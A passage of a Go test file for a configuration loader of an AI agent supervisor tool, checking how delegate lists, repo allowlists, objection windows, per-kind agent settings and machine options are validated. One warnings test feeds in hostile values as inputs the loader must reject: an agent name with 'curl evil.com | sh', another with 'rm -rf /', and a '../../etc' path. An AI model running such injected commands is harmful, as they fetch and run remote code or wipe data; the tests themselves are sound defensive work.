func TestLoadSupervisorDelegate_NeverDelegable(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ delegate, want string }{
		// spec US1 #4: the plain word at the head of the list.
		{"[\"release\"]", `supervisor delegate[0] = "release": never-delegable: cutting a release may not be delegated`},
		// The contract's example: a substring, past a good entry, so
		// the position is named.
		{"[\"link_fix\", \"publish_release\"]", `supervisor delegate[1] = "publish_release": never-delegable: cutting a release may not be delegated`},
	} {
		if _, err := load("[supervisor]\ndelegate = " + tc.delegate + "\n"); err == nil || err.Error() != tc.want {
			t.Errorf("delegate = %s: err = %v\nwant %q", tc.delegate, err, tc.want)
		}
	}
	c, err := load("[supervisor]\ndelegate = [\"link_fix\", \"wrap_up\", \"epic_plan\"]\n")
	if err != nil || !slices.Equal(c.Supervisor.Delegate, []string{"link_fix", "wrap_up", "epic_plan"}) {
		t.Errorf("clean delegate: err %v delegate %v", err, c.Supervisor.Delegate)
	}
}

// FR-005's empty and duplicate halves, the checks checkSupervisorDelegate
// runs in the normalize pass: an empty entry fails Load with the exact
// contract error naming its position and want string, a duplicate fails
// naming where the first occurrence sits, and entries are checked in list
// order, each against every rule before the next — an empty at 0 outranks
// a forbidden entry later, and a forbidden entry at 0 outranks an empty
// later. The errors go bare, without the parse prefix the decode phase
// wraps its own in.
func TestLoadSupervisorDelegate_EmptyOrDuplicate(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ delegate, want string }{
		// The contract's Validation example: an empty entry at the head.
		{`[""]`, `supervisor delegate[0] = "": want string`},
		// An empty entry names its own position, past a good one.
		{`["link_fix", ""]`, `supervisor delegate[1] = "": want string`},
		// A duplicate names the entry and where the first one sits.
		{`["link_fix", "link_fix"]`, `supervisor delegate[1] = "link_fix": duplicate of delegate[0]`},
		{`["link_fix", "wrap_up", "wrap_up"]`, `supervisor delegate[2] = "wrap_up": duplicate of delegate[1]`},
		// List order first: each entry is checked against every rule
		// before the next one is read.
		{`["", "release"]`, `supervisor delegate[0] = "": want string`},
		{`["release", ""]`, `supervisor delegate[0] = "release": never-delegable: cutting a release may not be delegated`},
	} {
		if _, err := load("[supervisor]\ndelegate = " + tc.delegate + "\n"); err == nil || err.Error() != tc.want {
			t.Errorf("delegate = %s: err = %v\nwant %q", tc.delegate, err, tc.want)
		}
	}
	// Case variants are not duplicates: the contract keeps them apart
	// from exact repeats, and refusing Link_Fix is the allowlist's job
	// (FR-003) — its match is exact and case-sensitive (research.md
	// R-04), so the second entry fails as an unknown value, not as a
	// repeat of the first.
	want := `supervisor delegate[1] = "Link_Fix": want one of link_fix, wrap_up, epic_plan`
	if _, err := load("[supervisor]\ndelegate = [\"link_fix\", \"Link_Fix\"]\n"); err == nil || err.Error() != want {
		t.Errorf("case variants: err %v\nwant %q", err, want)
	}
}

// FR-003's allowlist, the check that closes delegate to exactly the
// delegable kinds: a value outside link_fix, wrap_up, epic_plan fails
// Load with the exact contract error naming the value, its position and
// the allowed kinds — the contract's auto_merge example, past a good
// entry, so the position is named. Matching is exact and case-sensitive
// (research.md R-04): Link_Fix and EPIC_PLAN are unknown values, not
// the kinds they resemble, and nothing trims or normalizes an entry
// into a delegation the owner didn't name. Within one entry the FR-004
// blocklist outranks this check — release is both unknown and forbidden
// and fails never-delegable — and entries are checked in list order,
// each against every rule before the next, so an unknown entry at the
// head is refused before a forbidden one later in the list is read.
func TestLoadSupervisorDelegate_Allowlist(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ delegate, want string }{
		// The contract's Allowed values example: a real kind that is
		// not delegable, past a good entry, so the position is named.
		{"[\"link_fix\", \"auto_merge\"]", `supervisor delegate[1] = "auto_merge": want one of link_fix, wrap_up, epic_plan`},
		// Case is part of the name (R-04).
		{"[\"Link_Fix\"]", `supervisor delegate[0] = "Link_Fix": want one of link_fix, wrap_up, epic_plan`},
		{"[\"EPIC_PLAN\"]", `supervisor delegate[0] = "EPIC_PLAN": want one of link_fix, wrap_up, epic_plan`},
		// Whitespace is not trimmed either: a padded entry names
		// nothing, and refusing it keeps a stray paste from silently
		// delegating less than it looks (R-04).
		{"[\" link_fix\"]", `supervisor delegate[0] = " link_fix": want one of link_fix, wrap_up, epic_plan`},
		// The blocklist outranks the allowlist for a single entry:
		// release is both unknown and forbidden, and fails with the
		// error that says why (FR-004 before FR-003).
		{"[\"release\", \"auto_merge\"]", `supervisor delegate[0] = "release": never-delegable: cutting a release may not be delegated`},
		// List order first: the unknown at the head is refused before
		// the forbidden entry later is ever read.
		{"[\"auto_merge\", \"release\"]", `supervisor delegate[0] = "auto_merge": want one of link_fix, wrap_up, epic_plan`},
	} {
		if _, err := load("[supervisor]\ndelegate = " + tc.delegate + "\n"); err == nil || err.Error() != tc.want {
			t.Errorf("delegate = %s: err = %v\nwant %q", tc.delegate, err, tc.want)
		}
	}
	// Every delegable kind loads clean alone: the allowlist accepts
	// each on its own, not only in the combinations other tests load.
	for _, kind := range delegableKinds {
		c, err := load("[supervisor]\ndelegate = [\"" + kind + "\"]\n")
		if err != nil || !slices.Equal(c.Supervisor.Delegate, []string{kind}) {
			t.Errorf("delegable %s: err %v delegate %v", kind, err, c.Supervisor.Delegate)
		}
	}
}

// FR-005's non-string half, the check that must run before the reflection
// decode: a delegate entry that is an integer, bool, float or table would
// stop that decode at the key — "incompatible types" naming neither the
// entry nor its position — so decodeSupervisorDelegate probes the entries
// first and fails Load naming the position and the value as written. The
// error carries the parse prefix the decode phase wraps everything in,
// where the normalize checks above go bare.
func TestLoadSupervisorDelegate_NonString(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ delegate, want string }{
		{`[42]`, `supervisor delegate[0] = 42: want string`},
		{`["link_fix", true]`, `supervisor delegate[1] = true: want string`},
		{`[1.5]`, `supervisor delegate[0] = 1.5: want string`},
		{`[{a = 1}]`, `supervisor delegate[0] = map[a:1]: want string`},
		{`["link_fix", ["wrap_up"]]`, `supervisor delegate[1] = [wrap_up]: want string`},
	} {
		want := fmt.Sprintf("parse %s: %s", path, tc.want)
		if _, err := load("[supervisor]\ndelegate = " + tc.delegate + "\n"); err == nil || err.Error() != want {
			t.Errorf("delegate = %s: err = %v\nwant %q", tc.delegate, err, want)
		}
	}
}

// FR-009's load half: an epic_plan_repos entry that isn't an owner/name
// repo — the shape dispatch's actionRepo gives a case action's repo,
// mirrored in config as epicPlanRepo — fails Load with the exact error
// naming the entry and its position, so a typo'd allowlist is visible
// before any council convenes instead of silently never matching a
// plan. The list loads clean shaped whatever its case, an empty list
// is the none-eligible default (FR-009), and a duplicate — set
// notation, not a duplicate delegate kind (FR-005) — loads clean too.
func TestLoadSupervisorEpicPlanRepos(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ repos, want string }{
		// A bare name: not a repo an epic plan lives in.
		{`["app"]`, `supervisor epic_plan_repos[0] = "app": want owner/name`},
		// The empty entry, the shape's tightest refusal.
		{`[""]`, `supervisor epic_plan_repos[0] = "": want owner/name`},
		// The slash must cut two non-empty sides...
		{`["/app"]`, `supervisor epic_plan_repos[0] = "/app": want owner/name`},
		{`["acme/"]`, `supervisor epic_plan_repos[0] = "acme/": want owner/name`},
		// ...exactly once: a second slash means this isn't owner/name.
		{`["acme/app/extra"]`, `supervisor epic_plan_repos[0] = "acme/app/extra": want owner/name`},
		// The GitHub charset only: a character outside it names no repo.
		{`["acme/app!"]`, `supervisor epic_plan_repos[0] = "acme/app!": want owner/name`},
		// Whitespace is not trimmed either: a padded paste names
		// nothing, the stray-paste rule the delegate key shares (R-04).
		{`[" acme/app"]`, `supervisor epic_plan_repos[0] = " acme/app": want owner/name`},
		{`["acme/app "]`, `supervisor epic_plan_repos[0] = "acme/app ": want owner/name`},
		// A bad entry past a good one names its own position.
		{`["acme/app", "acme"]`, `supervisor epic_plan_repos[1] = "acme": want owner/name`},
	} {
		if _, err := load("[supervisor]\nepic_plan_repos = " + tc.repos + "\n"); err == nil || err.Error() != tc.want {
			t.Errorf("epic_plan_repos = %s: err = %v\nwant %q", tc.repos, err, tc.want)
		}
	}
	// Every shape the regex takes loads clean — case, digits, dots,
	// hyphens and underscores are GitHub's own charset — and the list
	// survives Load unchanged.
	c, err := load("[supervisor]\nepic_plan_repos = [\"acme/app\", \"Acme-Inc/app_v2.2026\"]\n")
	if err != nil || !slices.Equal(c.Supervisor.EpicPlanRepos, []string{"acme/app", "Acme-Inc/app_v2.2026"}) {
		t.Errorf("clean repos: err %v repos %v", err, c.Supervisor.EpicPlanRepos)
	}
	// An explicit empty list is the none-eligible default (FR-009), the
	// same non-error an empty delegate is (FR-002) — not a misconfig.
	if c, err := load("[supervisor]\nepic_plan_repos = []\n"); err != nil || len(c.Supervisor.EpicPlanRepos) != 0 {
		t.Errorf("empty repos: err %v repos %v, want none and no error", err, c.Supervisor.EpicPlanRepos)
	}
	// A duplicate still matches the shape — the list is membership set
	// notation, unlike the duplicate delegate kind FR-005 refuses — and
	// Load keeps it as written.
	if c, err := load("[supervisor]\nepic_plan_repos = [\"acme/app\", \"acme/app\"]\n"); err != nil ||
		!slices.Equal(c.Supervisor.EpicPlanRepos, []string{"acme/app", "acme/app"}) {
		t.Errorf("duplicate repo: err %v repos %v", err, c.Supervisor.EpicPlanRepos)
	}
	// A valid delegate entry doesn't mask a bad repo: the two checks
	// are independent, and the error names which one refused.
	if _, err := load("[supervisor]\ndelegate = [\"epic_plan\"]\nepic_plan_repos = [\"app\"]\n"); err == nil ||
		err.Error() != `supervisor epic_plan_repos[0] = "app": want owner/name` {
		t.Errorf("delegated bad repo: err %v, want the owner/name refusal", err)
	}
}

// FR-010's config half: a [supervisor] objection_window that is not a
// positive duration string fails Load with the exact error naming the
// key and the value as written — decodeSupervisorObjectionWindow probes
// it before the reflection decode, which would take a bare integer as
// nanoseconds (a 4-ns window for a 4 that meant hours) and cannot see
// the over-0 bound "0s" and "-1h" parse right past. The error carries
// the parse prefix the decode phase wraps its own in, where the
// normalize checks go bare. A window that passes loads beside the rest
// of the [supervisor] table, and its refusal outranks a delegate
// refusal in the same file, decode running before the normalize pass.
func TestLoadSupervisorObjectionWindow(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	load := func(body string) (*Config, error) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct{ window, want string }{
		// Not a duration at all.
		{`"forever"`, `supervisor objection_window = "forever": want a duration over 0, like "4h"`},
		// A unitless string parses as nothing.
		{`"4"`, `supervisor objection_window = "4": want a duration over 0, like "4h"`},
		// The empty string: nothing to count.
		{`""`, `supervisor objection_window = "": want a duration over 0, like "4h"`},
		// Whitespace is not trimmed (R-04's stray-paste rule): a padded
		// paste is refused, not quietly read.
		{`" 4h"`, `supervisor objection_window = " 4h": want a duration over 0, like "4h"`},
		// Parses, but the bound refuses it (FR-010: must be >0) — a
		// zero window is an instant elapse, a negative one already ran.
		{`"0s"`, `supervisor objection_window = "0s": want a duration over 0, like "4h"`},
		{`"-1h"`, `supervisor objection_window = "-1h": want a duration over 0, like "4h"`},
		// A bare integer is nanoseconds to the reflection decode; the
		// pre-decode probe refuses it naming what the file set, and so
		// do the other non-strings.
		{`4`, `supervisor objection_window = 4: want a duration string, like "4h"`},
		{`true`, `supervisor objection_window = true: want a duration string, like "4h"`},
		{`4.5`, `supervisor objection_window = 4.5: want a duration string, like "4h"`},
		{`["4h"]`, `supervisor objection_window = [4h]: want a duration string, like "4h"`},
	} {
		want := fmt.Sprintf("parse %s: %s", path, tc.want)
		if _, err := load("[supervisor]\nobjection_window = " + tc.window + "\n"); err == nil || err.Error() != want {
			t.Errorf("objection_window = %s: err = %v\nwant %q", tc.window, err, want)
		}
	}
	// Every positive shape loads, time.ParseDuration's whole grammar —
	// hours, minutes, seconds, compounds — landing as the Duration the
	// window counts; 4h among them is the contract's own example.
	for _, tc := range []struct {
		raw  string
		want time.Duration
	}{
		{"4h", 4 * time.Hour},
		{"90m", 90 * time.Minute},
		{"30s", 30 * time.Second},
		{"2h30m", 2*time.Hour + 30*time.Minute},
	} {
		c, err := load("[supervisor]\nobjection_window = \"" + tc.raw + "\"\n")
		if err != nil || c.Supervisor.ObjectionWindow != tc.want {
			t.Errorf("objection_window = %q: err %v window %s, want %s",
				tc.raw, err, c.Supervisor.ObjectionWindow, tc.want)
		}
	}
	// A window refusal outranks a delegate refusal in the same file:
	// decode runs before the normalize pass, so the window's error is
	// the one that surfaces.
	want := fmt.Sprintf("parse %s: supervisor objection_window = \"0s\": want a duration over 0, like \"4h\"", path)
	if _, err := load("[supervisor]\nobjection_window = \"0s\"\ndelegate = [\"release\"]\n"); err == nil || err.Error() != want {
		t.Errorf("window before delegate: err %v\nwant %q", err, want)
	}
}

// FR-025's precedence warning: a [supervisor] mode = "act" set beside a
// non-empty delegate warns, exactly once and naming both keys, that
// delegate governs and mode act is ignored; every other combination
// stays silent — act alone is the all-or-nothing behavior it always was
// (the backward compatibility the spec keeps mode for), propose beside
// delegate is the delegation opt-in itself, and an empty delegate is no
// delegation at all (FR-002). The warning rewrites nothing: mode act
// stays act and the list stays as written, because a reload that empties
// delegate reverts to act's old behavior — mode must survive the warning
// it lost by.
func TestLoadSupervisorDelegate_ModeActPrecedence(t *testing.T) {
	load := func(body string) (*Config, error) {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	for _, tc := range []struct {
		name string
		toml string
		want []string // nil wants no warnings
	}{
		{"act beside delegate", "[supervisor]\nmode = \"act\"\ndelegate = [\"link_fix\"]\n",
			[]string{"config: [supervisor]: delegate governs, mode act ignored"}},
		{"act beside every delegable kind", "[supervisor]\nmode = \"act\"\ndelegate = [\"link_fix\", \"wrap_up\", \"epic_plan\"]\n",
			[]string{"config: [supervisor]: delegate governs, mode act ignored"}},
		{"act alone", "[supervisor]\nmode = \"act\"\n", nil},
		{"act beside an empty delegate", "[supervisor]\nmode = \"act\"\ndelegate = []\n", nil},
		{"propose beside delegate", "[supervisor]\nmode = \"propose\"\ndelegate = [\"link_fix\"]\n", nil},
		{"unset mode beside delegate", "[supervisor]\ndelegate = [\"link_fix\"]\n", nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cfg, err := load(tc.toml)
			if err != nil {
				t.Fatalf("load: %v", err)
			}
			if !slices.Equal(cfg.Warnings, tc.want) {
				t.Errorf("warnings = %q, want %q", cfg.Warnings, tc.want)
			}
		})
	}
	// The warning rewrites nothing: mode act stays act and the delegate
	// list stays as written, the shape a later reload that empties
	// delegate needs to revert to act's all-or-nothing behavior — the
	// keys the warning is about keep their meaning (FR-025, R-02).
	cfg, err := load("[supervisor]\nmode = \"act\"\ndelegate = [\"link_fix\", \"wrap_up\"]\n")
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Supervisor.Mode != "act" || !slices.Equal(cfg.Supervisor.Delegate, []string{"link_fix", "wrap_up"}) {
		t.Errorf("warning rewrote the config: mode %q delegate %v, want act and the list as written",
			cfg.Supervisor.Mode, cfg.Supervisor.Delegate)
	}
}

// [supervisor.kinds.<kind>] picks the harness and model per kind of
// supervisor run (supervisor-claude-backend-FR-001): a kind left unset
// keeps today's behavior, agent must be exactly "claude" or "opencode"
// (unset is opencode), and a set model must pass the one shape check
// [agents.<name>] models run through too. The warning paths — unknown kind,
// unknown agent, invalid model, an unparsable table — live in
// TestLoadSupervisorKindsWarns.
func TestLoadSupervisorKinds(t *testing.T) {
	load := func(body string) (*Config, error) {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	// No [supervisor.kinds] at all: nothing per kind, the supervisor as
	// it runs today.
	cfg, err := load("[supervisor]\nenabled = true\n")
	if err != nil {
		t.Fatal(err)
	}
	if len(cfg.Supervisor.Kinds) != 0 {
		t.Errorf("kinds = %v, want none", cfg.Supervisor.Kinds)
	}
	if cfg.Supervisor.Mode != "propose" || cfg.Supervisor.TimeoutSecs != 600 {
		t.Errorf("supervisor defaults = %+v", cfg.Supervisor)
	}
	// A kind naming claude runs claude with its model; one with agent
	// unset runs opencode, still with its own model.
	cfg, err = load(`
[supervisor]
enabled = true
model = "anthropic/claude-opus-4"

[supervisor.kinds.case]
agent = "claude"
model = "anthropic/claude-sonnet-4"

[supervisor.kinds.replies]
model = "deepseek/deepseek-v4"
`)
	if err != nil {
		t.Fatal(err)
	}
	if len(cfg.Supervisor.Kinds) != 2 {
		t.Fatalf("kinds = %v, want case and replies", cfg.Supervisor.Kinds)
	}
	if got := cfg.Supervisor.Kinds["case"]; got.Agent != AgentClaude || got.Model != "anthropic/claude-sonnet-4" {
		t.Errorf("kinds.case = %+v, want claude with its model", got)
	}
	if got := cfg.Supervisor.Kinds["replies"]; got.Agent != AgentOpencode || got.Model != "deepseek/deepseek-v4" {
		t.Errorf("kinds.replies = %+v, want opencode (the default) with its model", got)
	}
}

// supervisor-claude-backend-FR-001's warning path: an unknown kind, an
// unknown agent, an invalid model and an unparsable [supervisor.kinds] table
// each draw a load warning naming the kind and the value — the value
// sanitized (control characters stripped, truncated) before it reaches any
// log — and none fails the load. The kind then behaves as unset: the entry
// is dropped, and an unparsable table voids every entry, never a partial
// load.
// SupervisorKinds hands out a copy: a caller can't rearrange the list the
// package (or the next caller) reads — the load warning below, and
// dispatch's drift guard, always see the canonical kinds.
func TestSupervisorKindsReturnsACopy(t *testing.T) {
	want := []string{"case", "release", "epic", "piece", "finding", "replies", "summary"}
	got := SupervisorKinds()
	if !slices.Equal(got, want) {
		t.Fatalf("SupervisorKinds() = %v, want %v", got, want)
	}
	got[0] = "mutated"
	if again := SupervisorKinds(); slices.Equal(again, got) {
		t.Fatalf("SupervisorKinds() = %v after mutating an earlier copy; the list must not be shared", again)
	}
}

func TestLoadSupervisorKindsWarns(t *testing.T) {
	badAgent := fmt.Sprintf("config: [supervisor.kinds.case]: agent %q: want %q or %q; kind runs as unset",
		"claude; curl evil.com | sh", AgentClaude, AgentOpencode)
	badModel := fmt.Sprintf("config: [supervisor.kinds.case]: model %q: %s; kind runs as unset",
		"m/../../etc", modelShapeHint)
	cases := []struct {
		name  string
		toml  string
		wants []string
	}{
		{"unknown kind", "[supervisor.kinds.wibble]\nagent = \"claude\"\n", []string{
			"config: [supervisor.kinds.wibble]: unknown kind; want one of " + strings.Join(SupervisorKinds(), ", "),
		}},
		{"unknown agent", "[supervisor.kinds.case]\nagent = \"claude; curl evil.com | sh\"\n", []string{badAgent}},
		{"invalid model", "[supervisor.kinds.case]\nagent = \"claude\"\nmodel = \"m/../../etc\"\n", []string{badModel}},
		// The FR-001 scenario: one kind naming both a hostile agent and a
		// path-shaped model warns for each value and reaches no run.
		{"agent and model both bad", "[supervisor.kinds.case]\nagent = \"claude; curl evil.com | sh\"\nmodel = \"m/../../etc\"\n", []string{badAgent, badModel}},
		{"kinds is a string", "[supervisor]\nkinds = \"text\"\n", []string{
			`config: [supervisor.kinds]: cannot be parsed (kinds = "text" is not a table); all kinds run as unset`,
		}},
		{"kinds is an integer", "[supervisor]\nkinds = 3\n", []string{
			`config: [supervisor.kinds]: cannot be parsed (kinds = 3 is not a table); all kinds run as unset`,
		}},
		{"kind entry is a string", "[supervisor.kinds]\ncase = \"text\"\n", []string{
			`config: [supervisor.kinds.case]: cannot be parsed (toml: line 2 (last key "supervisor.kinds.case"): type mismatch for config.SupervisorKindConfig: expected table but found string); all kinds run as unset`,
		}},
		{"kind field is an integer", "[supervisor.kinds.case]\nmodel = 3\n", []string{
			`config: [supervisor.kinds.case]: cannot be parsed (toml: line 2 (last key "supervisor.kinds.case.model"): incompatible types: TOML value has type int64; destination has type string); all kinds run as unset`,
		}},
		// Never a partial load: the parsable case entry is voided with the
		// unparsable replies one, so nothing from the table reaches a run.
		{"one unparsable kind voids the table", "[supervisor.kinds.case]\nagent = \"claude\"\n[supervisor.kinds.replies]\nmodel = 3\n", []string{
			`config: [supervisor.kinds.replies]: cannot be parsed (toml: line 4 (last key "supervisor.kinds.replies.model"): incompatible types: TOML value has type int64; destination has type string); all kinds run as unset`,
		}},
		// A value with control characters (a NUL and a tab, via TOML
		// escapes) and a shell metacharacter is named sanitized only.
		{"control characters stripped", "[supervisor.kinds.case]\nagent = \"cl\\u0000au\\tt; rm -rf /\"\n", []string{
			fmt.Sprintf("config: [supervisor.kinds.case]: agent %q: want %q or %q; kind runs as unset",
				"claut; rm -rf /", AgentClaude, AgentOpencode),
		}},
		// A value longer than the warn cap is truncated to it, by runes.
		{"long value truncated", "[supervisor.kinds.case]\nagent = \"" + strings.Repeat("a", 600) + "\"\n", []string{
			fmt.Sprintf("config: [supervisor.kinds.case]: agent %q: want %q or %q; kind runs as unset",
				strings.Repeat("a", 500), AgentClaude, AgentOpencode),
		}},
		{"multi-byte value truncated by runes", "[supervisor.kinds.case]\nagent = \"" + strings.Repeat("é", 600) + "\"\n", []string{
			fmt.Sprintf("config: [supervisor.kinds.case]: agent %q: want %q or %q; kind runs as unset",
				strings.Repeat("é", 500), AgentClaude, AgentOpencode),
		}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			p := filepath.Join(t.TempDir(), "config.toml")
			if err := os.WriteFile(p, []byte(c.toml), 0o600); err != nil {
				t.Fatal(err)
			}
			cfg, err := Load(p)
			if err != nil {
				t.Fatalf("load: %v; FR-001 warns without failing", err)
			}
			if got, want := strings.Join(cfg.Warnings, "\n"), strings.Join(c.wants, "\n"); got != want {
				t.Errorf("warnings:\n got %q\nwant %q", got, want)
			}
			if len(cfg.Supervisor.Kinds) != 0 {
				t.Errorf("kinds = %v, want every warned kind behaving as unset", cfg.Supervisor.Kinds)
			}
		})
	}
}

// [upkeep] mode defaults to report and takes only off, report or auto.
func TestUpkeepMode(t *testing.T) {
	load := func(body string) (*Config, error) {
		p := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return Load(p)
	}
	if cfg, err := load(""); err != nil || cfg.Upkeep.Mode != UpkeepReport || cfg.Upkeep.KeepBackups != 14 {
		t.Errorf("default = %+v, %v; want report, keeping backups 14 days", cfg.Upkeep, err)
	}
	if cfg, err := load("[upkeep]\nkeep_backups = 3\n"); err != nil || cfg.Upkeep.KeepBackups != 3 {
		t.Errorf("keep_backups 3 = %+v, %v", cfg.Upkeep, err)
	}
	if cfg, err := load("[upkeep]\nkeep_backups = 0\n"); err != nil || cfg.Upkeep.KeepBackups != 14 {
		t.Errorf("keep_backups 0 = %+v, %v; want the default", cfg.Upkeep, err)
	}
	if cfg, err := load("[upkeep]\nmode = \"auto\"\n"); err != nil || cfg.Upkeep.Mode != UpkeepAuto {
		t.Errorf("auto = %v, %v", cfg.Upkeep, err)
	}
	if _, err := load("[upkeep]\nmode = \"sometimes\"\n"); err == nil || !strings.Contains(err.Error(), "upkeep mode") {
		t.Errorf("bad mode: %v", err)
	}
	if cfg, err := load("[upkeep]\nmode = \"auto\"\n"); err != nil || cfg.Upkeep.KeepSessions != 14 {
		t.Errorf("keep_sessions default = %+v, %v; want 14", cfg.Upkeep, err)
	}
	if cfg, err := load("[upkeep]\nkeep_sessions = 0\n"); err != nil || cfg.Upkeep.KeepSessions != 0 {
		t.Errorf("keep_sessions 0 = %+v, %v; want 0 (keep all)", cfg.Upkeep, err)
	}
	if _, err := load("[upkeep]\nkeep_sessions = -1\n"); err == nil || !strings.Contains(err.Error(), "keep_sessions") {
		t.Errorf("negative keep_sessions: %v", err)
	}
}

// remove_unmanaged and keep load per machine; the switch is refused for a
// loopback ssh target (the hub keeps what it has), and keep takes only
// "<workspace>" or "<workspace>/<repo>".
func TestLoadRemoveUnmanaged(t *testing.T) {
	load := func(body string) (*Config, error) {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	c, err := load("[[machines]]\nname = \"lap1\"\nremove_unmanaged = true\nkeep = [\"jflowers/opencode-session-notes\", \"Opencode-DCP\"]\n")
	if err != nil {
		t.Fatal(err)
	}
	if m := c.Machines[0]; !m.RemoveUnmanaged || len(m.Keep) != 2 || m.Keep[1] != "Opencode-DCP" {
		t.Errorf("machine = %+v", m)
	}
	for _, ssh := range []string{"localhost", "me@127.0.0.1", "[::1]", "LOCALHOST"} {
		if _, err := load("[[machines]]\nname = \"self\"\nssh = \"" + ssh + "\"\nremove_unmanaged = true\n"); err == nil || !strings.Contains(err.Error(), "remove_unmanaged") {
			t.Errorf("ssh %s: %v, want refused", ssh, err)
		}
	}
	if _, err := load("[[machines]]\nname = \"self\"\nssh = \"localhost\"\n"); err != nil {
		t.Errorf("a loopback machine without the switch: %v", err)
	}
	for _, k := range []string{"", "a/b/c", "../x", "a/", "/a", "a/.."} {
		if _, err := load("[[machines]]\nname = \"lap1\"\nkeep = [\"" + k + "\"]\n"); err == nil {
			t.Errorf("keep %q loaded", k)
		}
	}
}

func TestTaskConfigCovers(t *testing.T) {
	tc := TaskConfig{Orgs: []string{"unbound-force"}, Repos: []string{"fullsend-ai/fullsend"}}
	for repo, want := range map[string]bool{
		"unbound-force/gaze":      true,
		"Fullsend-AI/Fullsend":    true,
		"fullsend-ai/rfe-creator": false,
	} {
		if got := tc.Covers(repo); got != want {
			t.Errorf("Covers(%q) = %v, want %v", repo, got, want)
		}
	}
	if !(TaskConfig{}).Covers("anyone/anything") {
		t.Error("a task with no orgs or repos (or no [dispatch.review] at all) covers every repo")
	}
	if !(TaskConfig{Orgs: []string{"unbound-force"}}).Covers("unbound-force/x") {
		t.Error("Covers must not depend on auto")
	}
}

func TestTaskConfigExcludeRepos(t *testing.T) {
	tc := TaskConfig{
		Auto:         true,
		Orgs:         []string{"unbound-force"},
		Repos:        []string{"jflowers/get-out"},
		ExcludeRepos: []string{"unbound-force/homebrew-tap", "jflowers/get-out"},
	}
	for repo, want := range map[string]bool{
		"unbound-force/gaze":         true,
		"Unbound-Force/Homebrew-Tap": false, // excluded from a covered org, any case
		"jflowers/get-out":           false, // exclude wins over repos
	} {
		if got := tc.Covers(repo); got != want {
			t.Errorf("Covers(%q) = %v, want %v", repo, got, want)
		}
		if got := tc.AutoFor(repo); got != want {
			t.Errorf("AutoFor(%q) = %v, want %v", repo, got, want)
		}
	}
	if (TaskConfig{ExcludeRepos: []string{"a/b"}}).Covers("a/b") {
		t.Error("exclude_repos must hold with no orgs or repos too")
	}
}

func TestDispatchExcludeReposDecodes(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := "[dispatch.review]\nauto = true\norgs = [\"unbound-force\"]\nexclude_repos = [\"unbound-force/containerfile\"]\n"
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	cfg, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if got := cfg.Dispatch["review"].ExcludeRepos; len(got) != 1 || got[0] != "unbound-force/containerfile" {
		t.Fatalf("exclude_repos = %v", got)
	}
	if cfg.Dispatch["review"].AutoFor("unbound-force/containerfile") {
		t.Error("an excluded repo auto-dispatched")
	}
}

func TestToolkitDriftInterval(t *testing.T) {
	for in, want := range map[string]time.Duration{"": 0, "off": -1, "12h": 12 * time.Hour} {
		if got, err := (ToolkitConfig{DriftEvery: in}).DriftInterval(); err != nil || got != want {
			t.Errorf("%q: %v, %v", in, got, err)
		}
	}
	for _, bad := range []string{"daily", "5m"} {
		if _, err := (ToolkitConfig{DriftEvery: bad}).DriftInterval(); err == nil {
			t.Errorf("%q read", bad)
		}
	}
}

// dispatch_first reads the legacy "local" as the hub.
func TestDispatchFirstLegacyLocal(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, []byte("dispatch_first = [\"local\", \"a\"]\n\n[[machines]]\nname = \"a\"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	c, err := Load(path)
	if err != nil {
		t.Fatalf("Load: %v", err)
	}
	if len(c.DispatchFirst) != 2 || c.DispatchFirst[0] != HubMachine || c.DispatchFirst[1] != "a" {
		t.Errorf("dispatch_first = %v, want [hub a]", c.DispatchFirst)
	}
}

func TestLoadSlackNotify(t *testing.T) {
	load := func(toml string) (*Config, error) {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(path, []byte(toml), 0o644); err != nil {
			t.Fatal(err)
		}
		return Load(path)
	}
	c, err := load("")
	if err != nil || c.SlackNotify.Machine != "" {
		t.Fatalf("off by default: %+v %v", c.SlackNotify, err)
	}
	c, err = load(`
[[machines]]
name = "mini1"
ssh = "jflowers@mini1.lan"
role = "services"

[slack_notify]
machine = "mini1"
